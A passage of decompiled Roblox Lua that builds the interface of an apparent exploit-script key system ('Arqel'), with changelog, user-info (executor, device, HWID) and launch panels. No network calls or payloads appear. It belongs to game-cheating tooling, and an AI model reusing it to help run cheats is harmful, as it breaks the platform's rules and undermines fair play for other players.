    v250.Parent = v246
    Instance.new("UICorner", v250).CornerRadius = UDim.new(0, 4)
    local v251 = Instance.new("UIStroke", v250)
    v251.Color = v12.Theme.Accent
    v251.Thickness = 2
    v251.Transparency = 1
    local v252 = Instance.new("Frame")
    v252.Size = UDim2.new(1, 0, 0, 50)
    v252.BackgroundColor3 = v12.Theme.Header
    v252.BorderSizePixel = 0
    v252.Parent = v250
    Instance.new("UICorner", v252).CornerRadius = UDim.new(0, 4)
    local v253 = Instance.new("Frame")
    v253.Size = UDim2.new(1, 0, 0, 8)
    v253.Position = UDim2.new(0, 0, 1, -8)
    v253.BackgroundColor3 = v12.Theme.Header
    v253.BorderSizePixel = 0
    v253.Parent = v252
    local v254 = Instance.new("Frame")
    v254.Size = UDim2.new(1, 0, 0, 1)
    v254.Position = UDim2.new(0, 0, 1, 0)
    v254.BackgroundColor3 = v12.Theme.Accent
    v254.BackgroundTransparency = 0.6
    v254.BorderSizePixel = 0
    v254.Parent = v252
    local v255 = Instance.new("ImageLabel")
    v255.Size = UDim2.new(0, 16, 0, 16)
    v255.Position = UDim2.new(0, 12, 0.5, 0)
    v255.AnchorPoint = Vector2.new(0, 0.5)
    v255.BackgroundTransparency = 1
    v255.Image = v49("changelog")
    v255.ImageColor3 = v12.Theme.Accent
    v255.ScaleType = Enum.ScaleType.Fit
    v255.Parent = v252
    local v256 = Instance.new("TextLabel")
    v256.Size = UDim2.new(1, -65, 1, 0)
    v256.Position = UDim2.new(0, 34, 0, 0)
    v256.BackgroundTransparency = 1
    v256.Text = "Changelog"
    v256.TextColor3 = v12.Theme.Text
    v256.TextSize = 16
    v256.Font = Enum.Font.ArimoBold
    v256.TextXAlignment = Enum.TextXAlignment.Left
    v256.Parent = v252
    local v257 = Instance.new("ImageButton")
    v257.Size = UDim2.new(0, 20, 0, 20)
    v257.Position = UDim2.new(1, -14, 0.5, 0)
    v257.AnchorPoint = Vector2.new(1, 0.5)
    v257.BackgroundTransparency = 1
    v257.Image = v49("close")
    v257.ImageColor3 = v12.Theme.TextDim
    v257.ScaleType = Enum.ScaleType.Fit
    v257.Parent = v252
    v257.MouseEnter:Connect(function()
        v4:Create(v257, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.Error}):Play()
    end)
    v257.MouseLeave:Connect(function()
        v4:Create(v257, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.TextDim}):Play()
    end)
    local v258 = Instance.new("ScrollingFrame")
    v258.Size = UDim2.new(1, 0, 1, -55)
    v258.Position = UDim2.new(0, 0, 0, 55)
    v258.BackgroundTransparency = 1
    v258.BorderSizePixel = 0
    v258.ScrollBarThickness = 4
    v258.ScrollBarImageColor3 = v12.Theme.Accent
    v258.CanvasSize = UDim2.new(0, 0, 0, 0)
    v258.AutomaticCanvasSize = Enum.AutomaticSize.Y
    v258.Parent = v250
    local v259 = Instance.new("UIPadding", v258)
    v259.PaddingLeft = UDim.new(0, 10)
    v259.PaddingRight = UDim.new(0, 10)
    v259.PaddingTop = UDim.new(0, 5)
    v259.PaddingBottom = UDim.new(0, 5)
    local v260 = Instance.new("UIListLayout", v258)
    v260.Padding = UDim.new(0, 10)
    v260.SortOrder = Enum.SortOrder.LayoutOrder

    for v261, v262 in ipairs(v12.Changelog) do
        local v263 = Instance.new("Frame")
        v263.Size = UDim2.new(1, 0, 0, 0)
        v263.AutomaticSize = Enum.AutomaticSize.Y
        v263.BackgroundTransparency = 1
        v263.LayoutOrder = v261 * 2
        v263.Parent = v258
        Instance.new("UIListLayout", v263).Padding = UDim.new(0, 5)
        local v264 = Instance.new("TextLabel")
        v264.Size = UDim2.new(1, 0, 0, 22)
        v264.BackgroundTransparency = 1
        v264.Text = v262.Version .. "  •  " .. v262.Date
        v264.TextColor3 = v12.Theme.Accent
        v264.TextSize = 14
        v264.Font = Enum.Font.ArimoBold
        v264.TextXAlignment = Enum.TextXAlignment.Left
        v264.LayoutOrder = 1
        v264.Parent = v263

        for v265, v266 in ipairs(v262.Changes) do
            local v267 = Instance.new("TextLabel")
            v267.Size = UDim2.new(1, 0, 0, 0)
            v267.AutomaticSize = Enum.AutomaticSize.Y
            v267.BackgroundTransparency = 1
            v267.Text = "  •  " .. v266
            v267.TextColor3 = v12.Theme.TextDim
            v267.TextSize = 12
            v267.Font = Enum.Font.ArimoBold
            v267.TextXAlignment = Enum.TextXAlignment.Left
            v267.TextWrapped = true
            v267.LayoutOrder = v265 + 1
            v267.Parent = v263
        end

        if v261 < # v12.Changelog then
            local v268 = Instance.new("Frame")
            v268.Size = UDim2.new(1, 0, 0, 2)
            v268.BackgroundTransparency = 1
            v268.LayoutOrder = v261 * 2 + 1
            v268.Parent = v258
            local v269 = Instance.new("Frame")
            v269.Size = UDim2.new(1, 0, 0, 2)
            v269.BackgroundColor3 = v12.Theme.Divider
            v269.BorderSizePixel = 0
            v269.Parent = v268
        end
    end

    local function v270(v271, v272, v273)
        v249 = not v249

        if not v249 then
            v4:Create(v251, TweenInfo.new(0.2), {Transparency = 1}):Play()
            v4:Create(v250, TweenInfo.new(0.3, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {Size = UDim2.new(0, 0, 0, v244)}):Play()
            v4:Create(v272, TweenInfo.new(0.3, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {Size = UDim2.new(0, v273, 0, v244)}):Play()

            if v271 then
                v4:Create(v271, TweenInfo.new(0.3), {Rotation = 0}):Play()
            end
        else
            v4:Create(v251, TweenInfo.new(0.2), {Transparency = 0.4}):Play()
            v4:Create(v250, TweenInfo.new(0.4, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Size = UDim2.new(0, v248, 0, v244)}):Play()
            v4:Create(v272, TweenInfo.new(0.4, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Size = UDim2.new(0, v273 + v247 + v248, 0, v244)}):Play()

            if v271 then
                v4:Create(v271, TweenInfo.new(0.3), {Rotation = 180}):Play()
            end
        end
    end

    v257.MouseButton1Click:Connect(function()
        if v249 then
            v270(nil, v242, v243)
        end
    end)
    return v250, v270, function()
        return v249
    end, v248
end

local function v274(v275, v276, v277, v278, v279, v280, v281)
    local v282 = v278 or 180
    local v283 = v281 or false
    local v284 = v277 < 300
    local v285 = v284 and 42 or 55
    local v286 = v284 and 24 or 28
    local v287 = v284 and 8 or 9
    local v288 = v284 and 10 or 11
    local v289 = v284 and 11 or 12
    local v290 = v284 and 3 or 5
    local v291 = Instance.new("Frame")
    v291.Name = "UserInfoPanel"
    v291.Size = UDim2.new(0, v283 and v282 or 0, 0, v277)
    v291.Position = UDim2.new(0, - v280, 0, 0)
    v291.AnchorPoint = Vector2.new(1, 0)
    v291.BackgroundColor3 = v12.Theme.Background
    v291.BorderSizePixel = 0
    v291.ClipsDescendants = true
    v291.Parent = v279
    Instance.new("UICorner", v291).CornerRadius = UDim.new(0, 4)
    local v292 = Instance.new("UIStroke", v291)
    v292.Color = v12.Theme.Accent
    v292.Thickness = 2
    local v293 = v283

    if not v293 then
        v293 = 1
    else
        v293 = 0.4
    end

    v292.Transparency = v293
    local v294 = Instance.new("Frame")
    v294.Size = UDim2.new(1, 0, 0, 50)
    v294.BackgroundColor3 = v12.Theme.Header
    v294.BorderSizePixel = 0
    v294.Parent = v291
    Instance.new("UICorner", v294).CornerRadius = UDim.new(0, 4)
    local v295 = Instance.new("Frame")
    v295.Size = UDim2.new(1, 0, 0, 8)
    v295.Position = UDim2.new(0, 0, 1, -8)
    v295.BackgroundColor3 = v12.Theme.Header
    v295.BorderSizePixel = 0
    v295.Parent = v294
    local v296 = Instance.new("Frame")
    v296.Size = UDim2.new(1, 0, 0, 1)
    v296.Position = UDim2.new(0, 0, 1, 0)
    v296.BackgroundColor3 = v12.Theme.Accent
    v296.BackgroundTransparency = 0.6
    v296.BorderSizePixel = 0
    v296.Parent = v294
    local v297 = Instance.new("ImageLabel")
    v297.Size = UDim2.new(0, 16, 0, 16)
    v297.Position = UDim2.new(0, 12, 0.5, 0)
    v297.AnchorPoint = Vector2.new(0, 0.5)
    v297.BackgroundTransparency = 1
    v297.Image = v49("user")
    v297.ImageColor3 = v12.Theme.Accent
    v297.ScaleType = Enum.ScaleType.Fit
    v297.Parent = v294
    local v298 = Instance.new("TextLabel")
    v298.Size = UDim2.new(1, -65, 1, 0)
    v298.Position = UDim2.new(0, 34, 0, 0)
    v298.BackgroundTransparency = 1
    v298.Text = "User Info"
    v298.TextColor3 = v12.Theme.Text
    v298.TextSize = 16
    v298.Font = Enum.Font.ArimoBold
    v298.TextXAlignment = Enum.TextXAlignment.Left
    v298.Parent = v294
    local v299 = Instance.new("ImageButton")
    v299.Size = UDim2.new(0, 20, 0, 20)
    v299.Position = UDim2.new(1, -14, 0.5, 0)
    v299.AnchorPoint = Vector2.new(1, 0.5)
    v299.BackgroundTransparency = 1
    v299.Image = v49("close")
    v299.ImageColor3 = v12.Theme.TextDim
    v299.ScaleType = Enum.ScaleType.Fit
    v299.Parent = v294
    v299.MouseEnter:Connect(function()
        v4:Create(v299, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.Error}):Play()
    end)
    v299.MouseLeave:Connect(function()
        v4:Create(v299, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.TextDim}):Play()
    end)
    local v300 = Instance.new("Frame")
    v300.Size = UDim2.new(1, 0, 1, -55)
    v300.Position = UDim2.new(0, 0, 0, 55)
    v300.BackgroundTransparency = 1
    v300.Parent = v291
    local v301 = Instance.new("UIPadding", v300)
    v301.PaddingLeft = UDim.new(0, 8)
    v301.PaddingRight = UDim.new(0, 8)
    local v302 = Instance.new("UIListLayout", v300)
    v302.Padding = UDim.new(0, v290)
    v302.SortOrder = Enum.SortOrder.LayoutOrder
    v302.HorizontalAlignment = Enum.HorizontalAlignment.Center
    v302.VerticalAlignment = Enum.VerticalAlignment.Center
    local v303 = v2(v10.LocalPlayer)
    local v304 = Instance.new("Frame")
    v304.Size = UDim2.new(0, v285 + 6, 0, v285 + 6)
    v304.BackgroundTransparency = 1
    v304.LayoutOrder = 1
    v304.Parent = v300
    local v305 = Instance.new("Frame")
    v305.Size = UDim2.new(1, 0, 1, 0)
    v305.Position = UDim2.new(0.5, 0, 0.5, 0)
    v305.AnchorPoint = Vector2.new(0.5, 0.5)
    v305.BackgroundColor3 = v12.Theme.Accent
    v305.BackgroundTransparency = 0.5
    v305.BorderSizePixel = 0
    v305.Parent = v304
    Instance.new("UICorner", v305).CornerRadius = UDim.new(0, 4)
    local v306 = Instance.new("UIStroke", v305)
    v306.Color = v12.Theme.Accent
    v306.Thickness = 1.5
    v306.Transparency = 0.3
    local v307 = Instance.new("Frame")
    v307.Size = UDim2.new(0, v285, 0, v285)
    v307.Position = UDim2.new(0.5, 0, 0.5, 0)
    v307.AnchorPoint = Vector2.new(0.5, 0.5)
    v307.BackgroundColor3 = v12.Theme.Input
    v307.BorderSizePixel = 0
    v307.ClipsDescendants = true
    v307.Parent = v304
    Instance.new("UICorner", v307).CornerRadius = UDim.new(0, 4)
    local v308 = Instance.new("ImageLabel")
    v308.Size = UDim2.new(1, 0, 1, 0)
    v308.Position = UDim2.new(0.5, 0, 0.5, 0)
    v308.AnchorPoint = Vector2.new(0.5, 0.5)
    v308.BackgroundTransparency = 1
    v308.ScaleType = Enum.ScaleType.Crop
    v308.Parent = v307
    pcall(function()
        v308.Image = v10:GetUserThumbnailAsync(v303.UserId or 0, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.Size150x150)
    end)
    local v309 = Instance.new("TextLabel")
    v309.Size = UDim2.new(1, 0, 0, v284 and 14 or 18)
    v309.BackgroundTransparency = 1
    v309.Text = "Welcome, " .. (v303 and v303.DisplayName or "User")
    v309.TextColor3 = v12.Theme.Text
    v309.TextSize = v289
    v309.Font = Enum.Font.ArimoBold
    v309.TextTruncate = Enum.TextTruncate.AtEnd
    v309.LayoutOrder = 2
    v309.Parent = v300
    local v310 = Instance.new("Frame")
    v310.Size = UDim2.new(1, 16, 0, 2)
    v310.Position = UDim2.new(0.5, 0, 0, 0)
    v310.AnchorPoint = Vector2.new(0.5, 0)
    v310.BackgroundColor3 = v12.Theme.Divider
    v310.BorderSizePixel = 0
    v310.LayoutOrder = 3
    v310.Parent = v300
    local v311 = Instance.new("Frame")
    v311.Size = UDim2.new(1, 0, 0, v286)
    v311.BackgroundTransparency = 1
    v311.LayoutOrder = 4
    v311.Parent = v300
    local v312 = Instance.new("TextLabel")
    v312.Size = UDim2.new(1, 0, 0, 11)
    v312.BackgroundTransparency = 1
    v312.Text = "Executor"
    v312.TextColor3 = v12.Theme.TextDim
    v312.TextSize = v287
    v312.Font = Enum.Font.ArimoBold
    v312.TextXAlignment = Enum.TextXAlignment.Left
    v312.Parent = v311
    local v313 = Instance.new("TextLabel")
    v313.Size = UDim2.new(1, 0, 0, 14)
    v313.Position = UDim2.new(0, 0, 0, 11)
    v313.BackgroundTransparency = 1
    v313.Text = v63()
    v313.TextColor3 = v12.Theme.Accent
    v313.TextSize = v288
    v313.Font = Enum.Font.ArimoBold
    v313.TextXAlignment = Enum.TextXAlignment.Left
    v313.TextTruncate = Enum.TextTruncate.AtEnd
    v313.Parent = v311
    local v314 = Instance.new("Frame")
    v314.Size = UDim2.new(1, 0, 0, v286)
    v314.BackgroundTransparency = 1
    v314.LayoutOrder = 5
    v314.Parent = v300
    local v315 = Instance.new("TextLabel")
    v315.Size = UDim2.new(1, 0, 0, 11)
    v315.BackgroundTransparency = 1
    v315.Text = "Device"
    v315.TextColor3 = v12.Theme.TextDim
    v315.TextSize = v287
    v315.Font = Enum.Font.ArimoBold
    v315.TextXAlignment = Enum.TextXAlignment.Left
    v315.Parent = v314
    local v316 = Instance.new("TextLabel")
    v316.Size = UDim2.new(1, 0, 0, 14)
    v316.Position = UDim2.new(0, 0, 0, 11)
    v316.BackgroundTransparency = 1
    v316.Text = v66()
    v316.TextColor3 = v12.Theme.Accent
    v316.TextSize = v288
    v316.Font = Enum.Font.ArimoBold
    v316.TextXAlignment = Enum.TextXAlignment.Left
    v316.TextTruncate = Enum.TextTruncate.AtEnd
    v316.Parent = v314
    local v317 = Instance.new("Frame")
    v317.Size = UDim2.new(1, 16, 0, 2)
    v317.Position = UDim2.new(0.5, 0, 0, 0)
    v317.AnchorPoint = Vector2.new(0.5, 0)
    v317.BackgroundColor3 = v12.Theme.Divider
    v317.BorderSizePixel = 0
    v317.LayoutOrder = 6
    v317.Parent = v300
    local v318 = Instance.new("Frame")
    v318.Size = UDim2.new(1, 0, 0, v286)
    v318.BackgroundTransparency = 1
    v318.LayoutOrder = 7
    v318.Parent = v300
    local v319 = Instance.new("TextLabel")
    v319.Size = UDim2.new(1, 0, 0, 11)
    v319.BackgroundTransparency = 1
    v319.Text = "HWID"
    v319.TextColor3 = v12.Theme.TextDim
    v319.TextSize = v287
    v319.Font = Enum.Font.ArimoBold
    v319.TextXAlignment = Enum.TextXAlignment.Left
    v319.Parent = v318
    local v320 = v70()
    local v321 = v73(v282 - 16 - 18 - 6, 5)
    local v322 = Instance.new("TextLabel")
    v322.Size = UDim2.new(1, -24, 0, 14)
    v322.Position = UDim2.new(0, 0, 0, 11)
    v322.BackgroundTransparency = 1
    v322.Text = v321
    v322.TextColor3 = v12.Theme.TextDim
    v322.TextSize = v284 and 9 or 10
    v322.Font = Enum.Font.ArimoBold
    v322.TextXAlignment = Enum.TextXAlignment.Left
    v322.TextTruncate = Enum.TextTruncate.AtEnd
    v322.Parent = v318
    local v323 = Instance.new("ImageButton")
    v323.Size = UDim2.new(0, 18, 0, 18)
    v323.Position = UDim2.new(1, 0, 0.5, 1)
    v323.AnchorPoint = Vector2.new(1, 0.5)
    v323.BackgroundTransparency = 1
    v323.Image = v49("copy")
    v323.ImageColor3 = v12.Theme.TextDim
    v323.ScaleType = Enum.ScaleType.Fit
    v323.Parent = v318
    v323.MouseEnter:Connect(function()
        v4:Create(v323, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.Accent}):Play()
    end)
    v323.MouseLeave:Connect(function()
        v4:Create(v323, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.TextDim}):Play()
    end)
    v323.MouseButton1Click:Connect(function()
        pcall(function()
            setclipboard(v320)
        end)
        v4:Create(v323, TweenInfo.new(0.1), {ImageColor3 = v12.Theme.Success}):Play()
        task.delay(0.3, function()
            v4:Create(v323, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.TextDim}):Play()
        end)
        v12:Notify("Copied", "HWID copied to clipboard", 2, "copy")
    end)
    local v324 = Instance.new("Frame")
    v324.Size = UDim2.new(1, 16, 0, 2)
    v324.Position = UDim2.new(0.5, 0, 0, 0)
    v324.AnchorPoint = Vector2.new(0.5, 0)
    v324.BackgroundColor3 = v12.Theme.Divider
    v324.BorderSizePixel = 0
    v324.LayoutOrder = 8
    v324.Parent = v300
    local v325 = Instance.new("Frame")
    v325.Size = UDim2.new(1, 0, 0, v284 and 30 or 38)
    v325.BackgroundTransparency = 1
    v325.LayoutOrder = 9
    v325.Parent = v300
    local v326 = Instance.new("Frame")
    v326.Size = UDim2.new(1, 0, 0, v284 and 18 or 22)
    v326.Position = UDim2.new(0.5, -8, 0, 0)
    v326.AnchorPoint = Vector2.new(0.5, 0)
    v326.BackgroundTransparency = 1
    v326.Parent = v325
    local v327 = Instance.new("UIListLayout", v326)
    v327.FillDirection = Enum.FillDirection.Horizontal
    v327.HorizontalAlignment = Enum.HorizontalAlignment.Center
    v327.VerticalAlignment = Enum.VerticalAlignment.Center
    v327.Padding = UDim.new(0, v284 and 4 or 6)
    local v328 = Instance.new("ImageLabel")
    v328.Size = UDim2.new(0, v284 and 14 or 16, 0, v284 and 14 or 16)
    v328.BackgroundTransparency = 1
    v328.Image = v49("clock")
    v328.ImageColor3 = v12.Theme.Accent
    v328.ScaleType = Enum.ScaleType.Fit
    v328.LayoutOrder = 1
    v328.Parent = v326
    local v329 = Instance.new("TextLabel")
    v329.Size = UDim2.new(0, 0, 1, 0)
    v329.AutomaticSize = Enum.AutomaticSize.X
    v329.BackgroundTransparency = 1
    v329.Text = v76()
    v329.TextColor3 = v12.Theme.Accent
    v329.TextSize = v284 and 14 or 16
    v329.Font = Enum.Font.ArimoBold
    v329.LayoutOrder = 2
    v329.Parent = v326
    local v330 = Instance.new("TextLabel")
    v330.Size = UDim2.new(1, 0, 0, v284 and 12 or 14)
    v330.Position = UDim2.new(0, -8, 0, v284 and 18 or 22)
    v330.BackgroundTransparency = 1
    v330.Text = v81()
    v330.TextColor3 = v12.Theme.TextDim
    v330.TextSize = v284 and 9 or 11
    v330.Font = Enum.Font.ArimoBold
    v330.TextXAlignment = Enum.TextXAlignment.Center
    v330.Parent = v325
    local v331 = true
    task.spawn(function()
        while v331 do
            if not v329.Parent then
                v331 = false
                break
            end

            v329.Text = v76()
            v330.Text = v81()
            task.wait(1)
        end
    end)
    v291.Destroying:Connect(function()
        v331 = false
    end)

    local function v332(v333, v334, v335)
        v283 = not v283
        local v336
        local v337
        local v338
        local v339
        local v340
        local v341
        local v342

        if not v283 then
            v4:Create(v292, TweenInfo.new(0.2), {Transparency = 1}):Play()
            v4:Create(v291, TweenInfo.new(0.3, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {Size = UDim2.new(0, 0, 0, v277)}):Play()
            v336 = v4.Create
            v337 = v334
            v338 = TweenInfo.new(0.3, Enum.EasingStyle.Quart, Enum.EasingDirection.In)
            v339 = {}
            v340 = UDim2.new
            v341 = 0
            v342 = v335
        else
            v4:Create(v292, TweenInfo.new(0.2), {Transparency = 0.4}):Play()
            v4:Create(v291, TweenInfo.new(0.4, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Size = UDim2.new(0, v282, 0, v277)}):Play()
            v336 = v4.Create
            v337 = v334
            v338 = TweenInfo.new(0.4, Enum.EasingStyle.Quart, Enum.EasingDirection.Out)
            v339 = {}
            v340 = UDim2.new
            v341 = 0
            v342 = v335 + v280 + v282
        end

        v339.Size = v340(v341, v342, 0, v277)
        v336(v4, v337, v338, v339):Play()
    end

    v299.MouseButton1Click:Connect(function()
        if v283 then
            v332(nil, v275, v276)
        end
    end)
    return v291, v332, function()
        return v283
    end, v282
end

local function v343()
    getgenv().SCRIPT_KEY = "KEYLESS"
    getgenv().ArqelLoaded = false
    v12:Notify("Access Granted", "Keyless access approved!", 3, "success")
    task.wait(0.3)

    if v12.Callbacks.OnSuccess then
        v12.Callbacks.OnSuccess()
    end
end

local function v344(v345, v346, v347, v348, v349, v350, v351)
    local v352 = v351.gui
    local v353 = Instance.new("Frame")
    v353.Name = "Container"
    v353.Size = UDim2.new(0, v345, 0, v347)
    v353.Position = UDim2.new(0.5, 0, 1.5, 0)
    v353.AnchorPoint = Vector2.new(0.5, 0.5)
    v353.BackgroundTransparency = 1
    v353.Parent = v352
    local v354 = Instance.new("Frame")
    v354.Name = "MainFrame"
    v354.Size = UDim2.new(0, v345, 0, v346)
    v354.Position = UDim2.new(0.5, 0, 0, 0)
    v354.AnchorPoint = Vector2.new(0.5, 0)
    v354.BackgroundColor3 = v12.Theme.Background
    v354.BorderSizePixel = 0
    v354.Parent = v353
    Instance.new("UICorner", v354).CornerRadius = UDim.new(0, 4)
    local v355 = Instance.new("UIStroke", v354)
    v355.Color = v12.Theme.Accent
    v355.Thickness = 2
    v355.Transparency = 0.4
    local v356, v357, v358, v359 = v274(v353, v345, v347, v348, v354, v350, false)
    local v360, v361, v362, v363 = v241(v353, v345, v347, v349, v354, v350)

    local function v364()
        local v365

        if v358() then
            v365 = v345 + v350 + v359
        end

        if v362() then
            v365 = v365 + v350 + v363
        end

        return v365
    end

    local function v366(v367)
        local v368 = v364()
        local v369
        local v370

        if not v358() then
            v369 = v367
            v370 = v368
        else
            v369 = v367
            v370 = v368 - v350 - v359
        end

        v357(v369, v353, v370)
    end

    local function v371(v372)
        local v373 = v364()
        local v374
        local v375

        if not v362() then
            v374 = v372
            v375 = v373
        else
            v374 = v372
            v375 = v373 - v350 - v363
        end

        v361(v374, v353, v375)
    end

    return {container = v353, mainFrame = v354, mainStroke = v355, toggleUser = v366, toggleCL = v371, isUserOpen = v358, isChangelogOpen = v362, closeAllPanels = function(v376, v377, v378)
        if v362() then
            v371(v377)
            task.wait(0.35)
        end

        if v358() then
            v366(v376)
            task.wait(0.35)
        end

        if v378 then
            v378()
        end
    end}
end

local function v379()
    local v380 = v11:FindFirstChild("ArqelKeylessSystem")

    if v380 then
        v380:Destroy()
    end

    local v381 = v11:FindFirstChild("ArqelKeySystem")

    if v381 then
        v381:Destroy()
    end

    v82()
    local v382 = v17()
    local v383 = Instance.new("ScreenGui")
    v383.Name = "ArqelKeylessSystem"
    v383.ResetOnSpawn = false
    v383.IgnoreGuiInset = true
    v383.Parent = v11
    local v384 = v344(300, 265, 265, 165, 200, 12, {gui = v383})
    local v385 = v384.container
    local v386 = v384.mainFrame
    local v387 = v384.mainStroke
    local v388 = Instance.new("Frame")
    v388.Size = UDim2.new(1, 0, 0, 50)
    v388.BackgroundColor3 = v12.Theme.Header
    v388.BorderSizePixel = 0
    v388.Active = true
    v388.Parent = v386
    Instance.new("UICorner", v388).CornerRadius = UDim.new(0, 4)
    local v389 = Instance.new("Frame")
    v389.Size = UDim2.new(1, 0, 0, 8)
    v389.Position = UDim2.new(0, 0, 1, -8)
    v389.BackgroundColor3 = v12.Theme.Header
    v389.BorderSizePixel = 0
    v389.Parent = v388
    local v390 = Instance.new("Frame")
    v390.Size = UDim2.new(1, 0, 0, 1)
    v390.Position = UDim2.new(0, 0, 1, 0)
    v390.BackgroundColor3 = v12.Theme.Accent
    v390.BackgroundTransparency = 0.6
    v390.BorderSizePixel = 0
    v390.Parent = v388
    local v391 = Instance.new("ImageLabel")
    v391.Size = UDim2.new(0, 30, 0, 30)
    v391.Position = UDim2.new(0, 14, 0.5, 0)
    v391.AnchorPoint = Vector2.new(0, 0.5)
    v391.BackgroundTransparency = 1
    v391.Image = v51()
    v391.ImageColor3 = v12.Theme.Text
    v391.ScaleType = Enum.ScaleType.Fit
    v391.Parent = v388
    local v392 = Instance.new("TextLabel")
    v392.Size = UDim2.new(1, -90, 1, 0)
    v392.Position = UDim2.new(0, 54, 0, 0)
    v392.BackgroundTransparency = 1
    v392.Text = v12.Appearance.Title
    v392.TextColor3 = v12.Theme.Text
    v392.TextSize = v382 and 24 or 26
    v392.Font = Enum.Font.ArimoBold
    v392.TextXAlignment = Enum.TextXAlignment.Left
    v392.Parent = v388
    local v393 = Instance.new("ImageButton")
    v393.Size = UDim2.new(0, 22, 0, 22)
    v393.Position = UDim2.new(1, -14, 0.5, 0)
    v393.AnchorPoint = Vector2.new(1, 0.5)
    v393.BackgroundTransparency = 1
    v393.Image = v49("close")
    v393.ImageColor3 = v12.Theme.TextDim
    v393.ScaleType = Enum.ScaleType.Fit
    v393.Parent = v388
    v393.MouseEnter:Connect(function()
        v4:Create(v393, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.Error}):Play()
    end)
    v393.MouseLeave:Connect(function()
        v4:Create(v393, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.TextDim}):Play()
    end)
    local v394 = Instance.new("Frame")
    v394.Size = UDim2.new(0.94, 0, 0, 52)
    v394.Position = UDim2.new(0.5, 0, 0, 60)
    v394.AnchorPoint = Vector2.new(0.5, 0)
    v394.BackgroundColor3 = v12.Theme.Success
    v394.BackgroundTransparency = 0.85
    v394.BorderSizePixel = 0
    v394.Parent = v386
    Instance.new("UICorner", v394).CornerRadius = UDim.new(0, 4)
    local v395 = Instance.new("UIStroke", v394)
    v395.Color = v12.Theme.Success
    v395.Thickness = 1
    v395.Transparency = 0.5
    local v396 = Instance.new("ImageLabel")
    v396.Size = UDim2.new(0, 24, 0, 24)
    v396.Position = UDim2.new(0, 16, 0.5, 0)
    v396.AnchorPoint = Vector2.new(0, 0.5)
    v396.BackgroundTransparency = 1
    v396.Image = v49("check")
    v396.ImageColor3 = v12.Theme.Success
    v396.ScaleType = Enum.ScaleType.Fit
    v396.Parent = v394
    local v397 = Instance.new("TextLabel")
    v397.Size = UDim2.new(1, -60, 1, 0)
    v397.Position = UDim2.new(0, 52, 0, 0)
    v397.BackgroundTransparency = 1
    v397.Text = "Access Granted"
    v397.TextColor3 = v12.Theme.Success
    v397.TextSize = v382 and 17 or 18
    v397.Font = Enum.Font.ArimoBold
    v397.TextXAlignment = Enum.TextXAlignment.Left
    v397.Parent = v394
    local v398 = Instance.new("TextLabel")
    v398.Size = UDim2.new(1, 0, 0, 20)
    v398.Position = UDim2.new(0.5, 0, 0, 120)
    v398.AnchorPoint = Vector2.new(0.5, 0)
    v398.BackgroundTransparency = 1
    v398.Text = "Keyless Script"
    v398.TextColor3 = v12.Theme.TextDim
    v398.TextSize = v382 and 14 or 15
    v398.Font = Enum.Font.ArimoBold
    v398.Parent = v386
    local v399 = Instance.new("Frame")
    v399.Size = UDim2.new(1, 0, 0, 3)
    v399.Position = UDim2.new(0, 0, 0, 148)
    v399.BackgroundColor3 = v12.Theme.Divider
    v399.BorderSizePixel = 0
    v399.Parent = v386
    local v400 = Instance.new("TextButton")
    v400.Size = UDim2.new(0.75, 0, 0, 42)
    v400.Position = UDim2.new(0.5, 0, 0, 163)
    v400.AnchorPoint = Vector2.new(0.5, 0)
    v400.BackgroundColor3 = v12.Theme.Accent
    v400.BorderSizePixel = 0
    v400.Text = ""
    v400.AutoButtonColor = false
    v400.Parent = v386
    Instance.new("UICorner", v400).CornerRadius = UDim.new(0, 4)
    local v401 = Instance.new("UIStroke", v400)
    v401.Color = v12.Theme.AccentHover
    v401.Thickness = 1
    v401.Transparency = 0.5
    local v402 = Instance.new("Frame")
    v402.Size = UDim2.new(1, 0, 1, 0)
    v402.BackgroundTransparency = 1
    v402.Parent = v400
    local v403 = Instance.new("UIListLayout", v402)
    v403.FillDirection = Enum.FillDirection.Horizontal
    v403.HorizontalAlignment = Enum.HorizontalAlignment.Center
    v403.VerticalAlignment = Enum.VerticalAlignment.Center
    v403.Padding = UDim.new(0, 8)
    local v404 = Instance.new("ImageLabel")
    v404.Size = UDim2.new(0, 18, 0, 18)
    v404.BackgroundTransparency = 1
    v404.Image = v49("shield")
    v404.ImageColor3 = v12.Theme.Text
    v404.ScaleType = Enum.ScaleType.Fit
    v404.LayoutOrder = 1
    v404.Parent = v402
    local v405 = Instance.new("TextLabel")
    v405.Size = UDim2.new(0, 0, 0, 18)
    v405.AutomaticSize = Enum.AutomaticSize.X
    v405.BackgroundTransparency = 1
    v405.Text = "Launch Script"
    v405.TextColor3 = v12.Theme.Text
    v405.TextSize = v382 and 14 or 15
    v405.Font = Enum.Font.ArimoBold
    v405.LayoutOrder = 2
    v405.Parent = v402
    v400.MouseEnter:Connect(function()
        v4:Create(v400, TweenInfo.new(0.15), {BackgroundColor3 = v12.Theme.AccentHover}):Play()
    end)
    v400.MouseLeave:Connect(function()
        v4:Create(v400, TweenInfo.new(0.15), {BackgroundColor3 = v12.Theme.Accent}):Play()
    end)
    local v406 = Instance.new("TextButton")
    v406.Size = UDim2.new(0, 36, 0, 36)
    v406.Position = UDim2.new(0.5, -44, 0, 213)
    v406.AnchorPoint = Vector2.new(0.5, 0)
    v406.BackgroundColor3 = v12.Theme.Background
    v406.BorderSizePixel = 0
    v406.Text = ""
    v406.AutoButtonColor = false
    v406.Parent = v386
    Instance.new("UICorner", v406).CornerRadius = UDim.new(0, 4)
    local v407 = Instance.new("ImageLabel")
    v407.Size = UDim2.new(0, 18, 0, 18)
    v407.Position = UDim2.new(0.5, 0, 0.5, 0)
    v407.AnchorPoint = Vector2.new(0.5, 0.5)
    v407.BackgroundTransparency = 1
    v407.Image = v49("user")
    v407.ImageColor3 = v12.Theme.TextDim
